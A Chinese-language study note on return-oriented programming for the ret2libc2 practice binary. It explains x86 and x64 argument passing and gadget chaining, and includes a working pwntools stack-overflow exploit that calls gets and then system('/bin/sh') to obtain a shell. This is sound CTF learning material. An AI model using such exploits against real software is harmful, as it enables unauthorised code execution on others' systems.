
- [[#前情提要：这也是个烧脑的概念（为实现复杂操作）|前情提要：这也是个烧脑的概念（为实现复杂操作）]]
- [[#开始，示例程序依旧是 ret2libc2|开始，示例程序依旧是 ret2libc2]]
- [[#重点概念讲解|重点概念讲解]]
- [[#根据我自己的理解，差不多是 要跳过几个参数 就用多少个pop。|根据我自己的理解，差不多是 要跳过几个参数 就用多少个pop。]]
- [[#针对ret2libc2，多个函数的ROP链可以这样写|针对ret2libc2，多个函数的ROP链可以这样写]]
	- [[#针对ret2libc2，多个函数的ROP链可以这样写#针对这里的payload，是因为：|针对这里的payload，是因为：]]


# 前情提要：这也是个烧脑的概念（为实现复杂操作）

**指在栈溢出后连续调用多个函数**，通过 `pop; ret` 等 gadget 衔接。  

**示例**：先泄露 libc 地址，再执行 `system("/bin/sh")`  
栈布局（从返回地址开始）：  
```
pop_rdi_ret_gadget   # 弹出下一条数据到 rdi，并 ret
leak_function_addr   # 要执行的第一函数
pop_rdi_ret_gadget   # 再次准备参数
binsh_addr
system_addr          # 第二函数
```

**作用**：  
- 实现复杂操作（如多次调用、参数传递）。  
- 绕过防护（如连续跳转）。  

**关键**：用 `ret` 结尾的 gadget 连接，确保栈指针（rsp）始终指向下一条指令地址。




# 开始，示例程序依旧是 ret2libc2

> [!WARNING]
> 这里有好几个概念 次次 看 次次 忘，这里一下子全部说清楚了
> 
> 
> 


# 重点概念讲解


**1. 函数调用时参数传递的规则不同**  
- **x86（32位）**：参数全部放在栈上。  
  调用 `system("/bin/sh")` 时：  
  ```
  栈顶（低地址）
  ...
  参数地址（/bin/sh 的地址）  ← 第一个参数
  返回地址（调用后返回哪里）
  system函数地址
  ...
  栈底（高地址）
  ```
  执行时：CPU 跳到 `system`，`system` 从栈上取第一个参数（即 `/bin/sh` 地址）。  

- **x64（64位）**：前 6 个参数先放寄存器，其余才放栈。  
  第一个参数放 `rdi` 寄存器。  
  所以调用 `system("/bin/sh")` 前必须让 `rdi = /bin/sh地址`。  

---

**2. ROP 链构造的区别**  

**x86 例子**（栈溢出后布局）：  
```
buffer填充 | 旧ebp | system地址 | 返回地址（如0） | /bin/sh地址
```
执行流程：  
1. 溢出覆盖返回地址为 `system地址`  
2. `system` 执行时，会把栈顶当做返回地址，再往下取参数。  
3. 所以我们在 `system地址` 后面放一个“返回地址”（可随意），再后面放参数。  

---

**x64 例子**（需要先设置 rdi）：  
```
buffer填充 | 旧rbp | pop rdi; ret地址 | /bin/sh地址 | system地址 | 0
```
执行流程：  
1. 溢出覆盖返回地址为 `pop rdi; ret` 地址  
2. CPU 执行 `pop rdi`：从栈顶弹出 `/bin/sh地址` 到 rdi  
3. 接着 `ret`：再从栈顶弹出 `system地址` 到 rip，跳转执行 system  
4. system 发现 rdi 已是参数，直接调用  

---

**3. 为什么 x86 不用 pop edi？**  
因为 x86 的参数在栈上，函数自己会从栈取参，不需要通过寄存器传递。  
所以 x86 的 ROP 链简单：直接覆盖栈，把参数放在函数地址后面即可。  

**4. 记忆口诀**  
- x86 → 参数在栈，布局：`函数地址 + 返回地址 + 参数1 + 参数2...`  
- x64 → 参数先在寄存器，布局：`pop rdi; ret地址 + 参数1 + 函数地址`  


# 根据我自己的理解，差不多是 要跳过几个参数 就用多少个pop。

目的是为了处理参数冲突，把参数弹出栈，然后存到对应的寄存器。

# 针对ret2libc2，多个函数的ROP链可以这样写

```python
from pwn import *

context(arch='i386', os='linux')

p = process('./ret2libc2')
# gdb.attach(p, "b *0x8048595")

payload = b'A' * 0x108 + p32(0)

bss = 0x804a02a
system = 0x80483d0
gets = 0x80483b0

pop = 0x0804839d

cmd = "/bin/sh"

payload += p32(gets)+p32(pop)+p32(bss)
payload += p32(system) + p32(pop)+p32(bss)


p.sendlineafter(b"libc2", payload)

p.sendline(cmd)

p.interactive()
```


## 针对这里的payload，是因为：

```python
payload = b'A'*0x108      # 填充到保存的ebp
          + p32(0)        # 覆盖保存的ebp（新ebp值，可随意）
          + p32(gets)     # 返回地址1：跳转到gets函数
          + p32(pop)      # gets返回后要去的地址（pop ebx; ret gadget）
          + p32(bss)      # gets的参数1：写入地址（/bin/sh字符串存放处）
          + p32(system)   # pop返回后跳转到system
          + p32(pop)      # system返回后去的地方（可忽略）
          + p32(bss)      # system的参数1：/bin/sh字符串地址
```

**执行流程**：

1. **溢出后函数返回**：
    
    - `ret` 弹出 `gets` 到 eip → 执行 `gets(bss)`
        
2. **gets执行**：
    
    - 从用户读取输入，写入 `bss` 地址（你后面发了 `cmd="/bin/sh"`）
        
    - gets返回时，从栈顶弹出 `pop` gadget 地址到 eip
        
3. **pop gadget执行**：
    
    - `pop ebx` 弹出栈顶的 `bss` 到 ebx（这里 ebx 无用，只是调整栈）
        
    - `ret` 弹出 `system` 到 eip → 执行 `system(bss)`
        
4. **system执行**：
    
    - 参数 `bss` 指向刚才写入的 "/bin/sh"
        
    - system 执行后弹出 `pop` 和 `bss`（实际上 system 不返回，这里只是占位）
        

---

**关键点**：

- x86 参数在栈上，所以 `gets(bss)` 的布局是：
    
    text
    
    gets地址
    返回地址（pop gadget）
    参数1（bss地址）
    
- `pop ebx; ret` 用于平衡栈：去掉 `bss` 参数，让 `ret` 能跳到 `system`。
    
- 最后 `system(bss)` 的布局同理。